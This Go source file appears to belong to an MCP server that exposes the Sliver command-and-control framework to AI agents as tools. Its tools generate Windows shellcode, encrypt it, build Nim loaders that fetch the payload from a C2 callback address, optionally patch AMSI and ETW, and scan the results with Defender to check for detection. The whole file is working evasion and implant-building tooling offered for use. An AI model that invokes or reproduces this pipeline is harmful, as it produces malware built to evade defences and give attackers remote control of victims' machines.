package mcpserver

import (
	"context"
	"fmt"
	"os"
	"path/filepath"
	"regexp"
	"strings"

	"github.com/Ch1ngg/sliver-mcp/internal/evasion"
	"github.com/modelcontextprotocol/go-sdk/mcp"
)

type encryptShellcodeInput struct {
	ShellcodePath string `json:"shellcode_path" jsonschema:"server-local path to raw shellcode"`
	OutputDir     string `json:"output_dir,omitempty" jsonschema:"output directory below WorkDir/evasion"`
}

type encryptShellcodeOutput struct {
	Status        string `json:"status"`
	PayloadEnc    string `json:"payload_enc"`
	CryptoKeysNim string `json:"crypto_keys_nim"`
	KeysReference string `json:"keys_reference"`
	SizeBytes     int    `json:"size_bytes"`
}

type buildLoadersInput struct {
	CallbackIP    string `json:"callback_ip" jsonschema:"C2 callback IPv4 or IPv6 address"`
	PayloadURL    string `json:"payload_url,omitempty" jsonschema:"HTTPS payload URL; defaults to https://callback_ip:443/payload.enc"`
	KeysDir       string `json:"keys_dir,omitempty" jsonschema:"server-local directory containing crypto_keys.nim"`
	OutputDir     string `json:"output_dir,omitempty" jsonschema:"output directory below WorkDir/evasion"`
	EnablePatches bool   `json:"enable_patches,omitempty" jsonschema:"enable the AMSI and ETW patch code"`
}

type buildLoadersOutput struct {
	Status       string `json:"status"`
	RemoteLoader string `json:"remote_loader"`
	LocalLoader  string `json:"local_loader"`
	RemoteSource string `json:"remote_source"`
	LocalSource  string `json:"local_source"`
	CallbackIP   string `json:"callback_ip"`
	PayloadURL   string `json:"payload_url"`
	Output       string `json:"output,omitempty"`
}

type evasionPipelineInput struct {
	C2URL         string `json:"c2_url" jsonschema:"Sliver C2 callback URL"`
	CallbackIP    string `json:"callback_ip" jsonschema:"loader callback IPv4 or IPv6 address"`
	HostLabel     string `json:"host_label,omitempty" jsonschema:"single safe output label; default target1"`
	PayloadURL    string `json:"payload_url,omitempty" jsonschema:"optional HTTPS URL for payload.enc"`
	EnablePatches bool   `json:"enable_patches,omitempty" jsonschema:"enable optional loader patches"`
}

type evasionPipelineStep struct {
	Step   string `json:"step"`
	Status string `json:"status"`
	Result any    `json:"result,omitempty"`
}

type evasionPipelineOutput struct {
	Status       string                `json:"status"`
	FailedAt     string                `json:"failed_at,omitempty"`
	Error        string                `json:"error,omitempty"`
	HostLabel    string                `json:"host_label,omitempty"`
	Shellcode    string                `json:"shellcode,omitempty"`
	PayloadEnc   string                `json:"payload_enc,omitempty"`
	RemoteLoader string                `json:"remote_loader,omitempty"`
	LocalLoader  string                `json:"local_loader,omitempty"`
	Steps        []evasionPipelineStep `json:"steps"`
}

type preflightDefenderInput struct {
	FilePath string `json:"file_path" jsonschema:"Windows server-local file path to scan"`
}

type preflightDefenderOutput struct {
	Status   string `json:"status"`
	File     string `json:"file"`
	Detail   string `json:"detail"`
	ExitCode int    `json:"exit_code"`
}

func (s *Service) evasionDependencies() *evasion.Engine {
	if s.evasion == nil {
		s.evasion = evasion.DefaultEngine()
	}
	return s.evasion
}

func (s *Service) evasionDirectory(requested, defaultSubdir string) (string, string, error) {
	if s.workDir == "" {
		return "", "", fmt.Errorf("server work directory is not configured")
	}
	workDir, err := filepath.Abs(s.workDir)
	if err != nil {
		return "", "", fmt.Errorf("resolve work directory: %w", err)
	}
	if err := os.MkdirAll(workDir, 0o700); err != nil {
		return "", "", fmt.Errorf("create work directory: %w", err)
	}
	workDir, err = filepath.EvalSymlinks(workDir)
	if err != nil {
		return "", "", fmt.Errorf("resolve real work directory: %w", err)
	}
	root := filepath.Join(workDir, "evasion")
	directory := root
	if defaultSubdir != "" {
		directory = filepath.Join(root, defaultSubdir)
	}
	if requested != "" {
		if filepath.IsAbs(requested) {
			directory = filepath.Clean(requested)
		} else {
			directory = filepath.Join(root, requested)
		}
	}
	rel, err := filepath.Rel(root, directory)
	if err != nil || rel == ".." || strings.HasPrefix(rel, ".."+string(filepath.Separator)) || filepath.IsAbs(rel) {
		return "", "", fmt.Errorf("output_dir must stay below WorkDir/evasion")
	}
	workRel, err := filepath.Rel(workDir, directory)
	if err != nil {
		return "", "", fmt.Errorf("resolve evasion output directory: %w", err)
	}
	return directory, workRel, nil
}

func (s *Service) encryptShellcodeArtifact(input encryptShellcodeInput) (encryptShellcodeOutput, error) {
	if err := validateRequired(input.ShellcodePath, "shellcode_path"); err != nil {
		return encryptShellcodeOutput{}, err
	}
	shellcode, err := os.ReadFile(input.ShellcodePath)
	if err != nil {
		return encryptShellcodeOutput{}, fmt.Errorf("read shellcode: %w", err)
	}
	encrypted, err := evasion.EncryptShellcode(shellcode, s.evasionDependencies().Random)
	if err != nil {
		return encryptShellcodeOutput{}, fmt.Errorf("encrypt shellcode: %w", err)
	}
	_, relativeDir, err := s.evasionDirectory(input.OutputDir, "")
	if err != nil {
		return encryptShellcodeOutput{}, err
	}
	payloadPath, err := s.writeArtifact(filepath.Join(relativeDir, "payload.enc"), "", encrypted.Ciphertext)
	if err != nil {
		return encryptShellcodeOutput{}, err
	}
	keysPath, err := s.writeArtifact(filepath.Join(relativeDir, "crypto_keys.nim"), "", []byte(encrypted.NimModule))
	if err != nil {
		return encryptShellcodeOutput{}, err
	}
	referencePath, err := s.writeArtifact(filepath.Join(relativeDir, "keys_reference.txt"), "", []byte(encrypted.KeysReference))
	if err != nil {
		return encryptShellcodeOutput{}, err
	}
	return encryptShellcodeOutput{
		Status: "encrypted", PayloadEnc: payloadPath, CryptoKeysNim: keysPath,
		KeysReference: referencePath, SizeBytes: len(encrypted.Ciphertext),
	}, nil
}

func (s *Service) encryptShellcode(_ context.Context, _ *mcp.CallToolRequest, input encryptShellcodeInput) (*mcp.CallToolResult, any, error) {
	output, err := s.encryptShellcodeArtifact(input)
	if err != nil {
		return errorResult(err), nil, nil
	}
	return jsonResult(output), nil, nil
}

func nonemptyLoader(path, description string) error {
	if path == "" {
		return fmt.Errorf("%s path was not returned", description)
	}
	info, err := os.Lstat(path)
	if err != nil {
		return fmt.Errorf("inspect %s: %w", description, err)
	}
	if !info.Mode().IsRegular() || info.Size() == 0 {
		return fmt.Errorf("%s is not a regular nonempty file", description)
	}
	return nil
}

func (s *Service) buildLoaderArtifacts(ctx context.Context, input buildLoadersInput) (buildLoadersOutput, error) {
	if err := validateRequired(input.CallbackIP, "callback_ip"); err != nil {
		return buildLoadersOutput{}, err
	}
	if err := evasion.ValidateLoaderConnection(input.CallbackIP, input.PayloadURL); err != nil {
		return buildLoadersOutput{}, err
	}
	outputDir, relativeDir, err := s.evasionDirectory(input.OutputDir, "")
	if err != nil {
		return buildLoadersOutput{}, err
	}
	workDir, err := filepath.Abs(s.workDir)
	if err != nil {
		return buildLoadersOutput{}, fmt.Errorf("resolve work directory: %w", err)
	}
	workDir, err = filepath.EvalSymlinks(workDir)
	if err != nil {
		return buildLoadersOutput{}, fmt.Errorf("resolve real work directory: %w", err)
	}
	outputDir, err = securePrepareArtifactDirectory(workDir, relativeDir)
	if err != nil {
		return buildLoadersOutput{}, fmt.Errorf("prepare secure evasion output directory: %w", err)
	}
	writeBuildFile := func(path string, data []byte) error {
		relativePath, err := filepath.Rel(workDir, path)
		if err != nil || relativePath == ".." || strings.HasPrefix(relativePath, ".."+string(filepath.Separator)) || filepath.IsAbs(relativePath) {
			return fmt.Errorf("build artifact path must stay below WorkDir")
		}
		_, err = s.writeArtifact(relativePath, "", data)
		return err
	}
	keysDir := input.KeysDir
	if keysDir == "" {
		keysDir = outputDir
	} else if !filepath.IsAbs(keysDir) {
		keysDir, err = filepath.Abs(keysDir)
		if err != nil {
			return buildLoadersOutput{}, fmt.Errorf("resolve keys_dir: %w", err)
		}
	}
	builder := s.evasionDependencies().Loaders
	if builder == nil {
		builder = &evasion.Compiler{Runner: s.evasionDependencies().Commands}
	}
	built, err := builder.Build(ctx, evasion.BuildOptions{
		CallbackIP: input.CallbackIP, PayloadURL: input.PayloadURL, KeysDir: keysDir,
		OutputDir: outputDir, EnablePatches: input.EnablePatches, WriteFile: writeBuildFile,
	})
	if err != nil {
		return buildLoadersOutput{}, fmt.Errorf("build loaders: %w", err)
	}
	if err := nonemptyLoader(built.RemoteLoader, "remote loader"); err != nil {
		return buildLoadersOutput{}, err
	}
	if err := nonemptyLoader(built.LocalLoader, "local loader"); err != nil {
		return buildLoadersOutput{}, err
	}
	if built.PayloadURL == "" {
		built.PayloadURL = evasion.DefaultPayloadURL(input.CallbackIP)
	}
	return buildLoadersOutput{
		Status: "built", RemoteLoader: built.RemoteLoader, LocalLoader: built.LocalLoader,
		RemoteSource: built.RemoteSource, LocalSource: built.LocalSource,
		CallbackIP: input.CallbackIP, PayloadURL: built.PayloadURL, Output: built.Output,
	}, nil
}

func (s *Service) buildLoaders(ctx context.Context, _ *mcp.CallToolRequest, input buildLoadersInput) (*mcp.CallToolResult, any, error) {
	output, err := s.buildLoaderArtifacts(ctx, input)
	if err != nil {
		return errorResult(err), nil, nil
	}
	return jsonResult(output), nil, nil
}

var hostLabelPattern = regexp.MustCompile(`^[A-Za-z0-9][A-Za-z0-9._-]{0,63}$`)

func pipelineError(output evasionPipelineOutput, stageErr *evasion.StageError) (*mcp.CallToolResult, any, error) {
	output.Status = "failed"
	output.FailedAt = stageErr.Stage
	output.Error = stageErr.Err.Error()
	result := jsonResult(output)
	result.IsError = true
	return result, nil, nil
}

func (s *Service) evasionPipeline(ctx context.Context, _ *mcp.CallToolRequest, input evasionPipelineInput) (*mcp.CallToolResult, any, error) {
	if input.HostLabel == "" {
		input.HostLabel = "target1"
	}
	if !hostLabelPattern.MatchString(input.HostLabel) || input.HostLabel == "." || input.HostLabel == ".." {
		return errorResult(fmt.Errorf("host_label must be 1-64 safe filename characters")), nil, nil
	}
	if err := evasion.ValidateLoaderConnection(input.CallbackIP, input.PayloadURL); err != nil {
		return errorResult(err), nil, nil
	}
	output := evasionPipelineOutput{HostLabel: input.HostLabel, Steps: make([]evasionPipelineStep, 0, 4)}
	generated, err := s.generateArtifact(ctx, generateInput{
		C2URL: input.C2URL, TargetOS: "windows", Arch: "amd64", OutputFormat: "shellcode",
		SavePath: filepath.Join("evasion", input.HostLabel, "shellcode.bin"),
	})
	if err != nil {
		return pipelineError(output, &evasion.StageError{Stage: "generate", Err: err})
	}
	output.Shellcode = generated.SavePath
	output.Steps = append(output.Steps, evasionPipelineStep{Step: "generate_shellcode", Status: "complete", Result: generated})

	encrypted, err := s.encryptShellcodeArtifact(encryptShellcodeInput{ShellcodePath: generated.SavePath, OutputDir: input.HostLabel})
	if err != nil {
		return pipelineError(output, &evasion.StageError{Stage: "encrypt", Err: err})
	}
	output.PayloadEnc = encrypted.PayloadEnc
	output.Steps = append(output.Steps, evasionPipelineStep{Step: "encrypt_shellcode", Status: "complete", Result: encrypted})

	built, err := s.buildLoaderArtifacts(ctx, buildLoadersInput{
		CallbackIP: input.CallbackIP, PayloadURL: input.PayloadURL,
		KeysDir: filepath.Dir(encrypted.CryptoKeysNim), OutputDir: input.HostLabel,
		EnablePatches: input.EnablePatches,
	})
	if err != nil {
		return pipelineError(output, &evasion.StageError{Stage: "build", Err: err})
	}
	output.Steps = append(output.Steps, evasionPipelineStep{Step: "build_loaders", Status: "complete", Result: built})

	outputDir := filepath.Dir(built.RemoteLoader)
	remoteFinal := filepath.Join(outputDir, input.HostLabel+"_remote.exe")
	if err := os.Rename(built.RemoteLoader, remoteFinal); err != nil {
		return pipelineError(output, &evasion.StageError{Stage: "rename_remote", Err: fmt.Errorf("rename remote loader: %w", err)})
	}
	localFinal := filepath.Join(outputDir, input.HostLabel+"_local.exe")
	if err := os.Rename(built.LocalLoader, localFinal); err != nil {
		return pipelineError(output, &evasion.StageError{Stage: "rename_local", Err: fmt.Errorf("rename local loader: %w", err)})
	}
	output.RemoteLoader = remoteFinal
	output.LocalLoader = localFinal
	output.Steps = append(output.Steps, evasionPipelineStep{Step: "rename_loaders", Status: "complete", Result: map[string]string{"remote_loader": remoteFinal, "local_loader": localFinal}})
	output.Status = "complete"
	return jsonResult(output), nil, nil
}

func (s *Service) preflightDefender(ctx context.Context, _ *mcp.CallToolRequest, input preflightDefenderInput) (*mcp.CallToolResult, any, error) {
	dependencies := s.evasionDependencies()
	result, err := evasion.PreflightDefender(ctx, dependencies.Commands, dependencies.GOOS, input.FilePath)
	if err != nil {
		return errorResult(err), nil, nil
	}
	return jsonResult(preflightDefenderOutput{Status: result.Status, File: result.File, Detail: result.Detail, ExitCode: result.ExitCode}), nil, nil
}

func (s *Service) registerEvasionTools() {
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_encrypt_shellcode", Description: "Encrypt raw shellcode with AES-256-CBC and generate matching Nim key material."}, s.encryptShellcode)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_build_loaders", Description: "Generate and cross-compile remote and local Nim loaders; requires Nim and MinGW."}, s.buildLoaders)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_evasion_pipeline", Description: "Generate shellcode, encrypt it, build both loaders, and rename outputs with fail-fast stages."}, s.evasionPipeline)
	mcp.AddTool(s.Server, &mcp.Tool{Name: "sliver_preflight_defender", Description: "Run a local Windows MpCmdRun custom file scan; only rc 0 is CLEAN and rc 2 is DETECTED."}, s.preflightDefender)
}
